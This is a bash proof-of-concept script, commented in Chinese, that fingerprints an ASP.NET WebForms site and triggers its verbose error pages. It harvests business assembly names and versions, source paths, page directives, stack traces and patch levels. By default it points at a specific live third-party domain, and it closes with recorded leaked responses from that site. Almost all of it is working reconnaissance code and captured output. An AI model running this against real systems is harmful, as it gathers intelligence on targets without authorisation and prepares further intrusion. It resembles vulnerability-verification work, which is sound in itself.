#!/usr/bin/env bash
# ASP.NET WebForms 预编译站点 + customErrors=Off
#   → 匿名 GET 真实存在页面即回显 程序集名/精确版本、源码虚拟路径、页面指令原文、完整调用栈
# 前置：目标可达；无需认证/Cookie；只读 GET；建议单线程、每次间隔 ≥5s
# 用法: bash aspnet_precompiled_assembly_ysod_leak.sh https://TARGET [/子应用/index.aspx]
set -u

T="${1:-https://vips.99.com}"; T="${T%/}"
SUB="${2:-/Web20/index.aspx}"
CTRL="${CTRL:-${SUB%/*}/login.aspx}"
OUT="${OUTDIR:-./ysod_out}"; mkdir -p "$OUT"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo "== 0) 指纹头：确认是 IIS/ASP.NET 栈 =="
curl -sS -k -m 25 -o /dev/null -D - -A "$UA" "$T/" \
  | grep -iE '^(HTTP/|server:|x-aspnet|x-powered-by|x-aspnetmvc)'

echo
echo "== 1) 根应用 GET / ：触发分析器错误（页面级程序集缺失）=="
curl -sS -k -m 25 -A "$UA" -o "$OUT/root.html" \
     -w 'HTTP %{http_code}  size %{size_download}  ct %{content_type}\n' "$T/"
grep -aoE '分析器错误消息[^<]{0,60}|未能加载程序集[^<]{0,90}|源文件: */[^<]{0,60}|行: *[0-9]+|<%@ *page[^>]*%>|System\.[A-Za-z.]+Exception|Microsoft \.NET Framework 版本:[0-9.]+|ASP\.NET 版本:[0-9.]+' \
  "$OUT/root.html" | head -n 25

echo
echo "== 2) 子应用 GET $SUB ：类型加载失败（泄露业务程序集名与精确版本）=="
sleep 5
curl -sS -k -m 25 -A "$UA" -o "$OUT/sub.html" \
     -w 'HTTP %{http_code}  size %{size_download}  ct %{content_type}\n' "$T$SUB"
grep -aoE '分析器错误消息[^<]{0,60}|未能从程序集[^<]{0,140}|中加载类型“[^”]{0,80}|源文件: */[^<]{0,60}|行: *[0-9]+|<%@ *master[^>]*%>|System\.[A-Za-z.]+Exception|Microsoft \.NET Framework 版本:[0-9.]+|ASP\.NET 版本:[0-9.]+' \
  "$OUT/sub.html" | head -n 30

echo
echo "== 3) 阴性对照 GET $CTRL ：应为 404，证明上面的 500 不是 WAF 统一伪造 =="
sleep 5
curl -sS -k -m 25 -A "$UA" -o "$OUT/404.html" \
     -w 'HTTP %{http_code}  size %{size_download}  ct %{content_type}\n' "$T$CTRL"
grep -aoE '无法找到资源|HTTP 错误 404[^<]{0,40}' "$OUT/404.html" | head -n 2

echo
echo '== 判据 =='
echo '成立: (1) 两个真实页面均 500 且 Content-Length 数千字节级;'
echo '      (2) 正文含「分析器错误消息」+「源文件: /xxx.aspx|.master 行: N」+「<程序集名>, Version=x.y.z.w」;'
echo '      (3) 对照页 404 且长度明显不同。'
echo '产出情报: 业务程序集名/Version、MasterPage 与 Page 类名/命名空间、源码虚拟目录、ASP.NET 精确版本。'
echo
echo '== 二次取样 ASP.NET 版本（判后端是否多节点补丁不一致）=='
for i in 1 2 3; do
  sleep 5
  v=$(curl -sS -k -m 25 -A "$UA" "$T$SUB" | grep -aoE 'ASP\.NET 版本:[0-9.]+' | head -n 1)
  echo "  sample#$i  ${v:-<未取到>}"
done

cat <<'NOTE'
--------------------------------------------------------------------------------
原始请求（最小复现，两个页面各一发）：

GET / HTTP/1.1
Host: <target>
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0

→ HTTP/1.1 500 Internal Server Error
  X-Aspnet-Version: 4.0.30319
  分析器错误消息: 未能加载程序集“App_Web_default.aspx.cdcab7d2”。请确保在访问该页之前已经编译了此程序集。
  源文件: /default.aspx    行: 1
  行 1: <%@ page language="C#" autoeventwireup="true" inherits="_Default, App_Web_default.aspx.cdcab7d2" %>

GET /Web20/index.aspx HTTP/1.1
Host: <target>
User-Agent: Mozilla/5.0 ... Chrome/131.0.0.0

→ HTTP/1.1 500 Internal Server Error
  分析器错误消息: 未能从程序集“EnVipStoreWeb, Version=1.11.1.1219, Culture=neutral, PublicKeyToken=null”中加载类型“Web20_MasterPage”。
  源文件: /Web20/MasterPage.master    行: 1
  行 1: <%@ master language="C#" autoeventwireup="true" inherits="Web20_MasterPage, EnVipStoreWeb" %>
  版本信息: Microsoft .NET Framework 版本:4.0.30319; ASP.NET 版本:4.8.4762.0   ← 复核时同一 URL 曾返回 4.8.4494.0
  异常堆栈: [TypeLoadException: 未能从程序集“EnVipStoreWeb, ...”中加载类型“Web20_MasterPage”。]
            System.Web.Compilation.BuildManager.GetType(...)
            [HttpParseException: 分析器错误消息: ...]

GET /Web20/login.aspx  （阴性对照）
→ HTTP/1.1 404 Not Found（ASP.NET「无法找到资源」页，约 4KB）
--------------------------------------------------------------------------------
NOTE
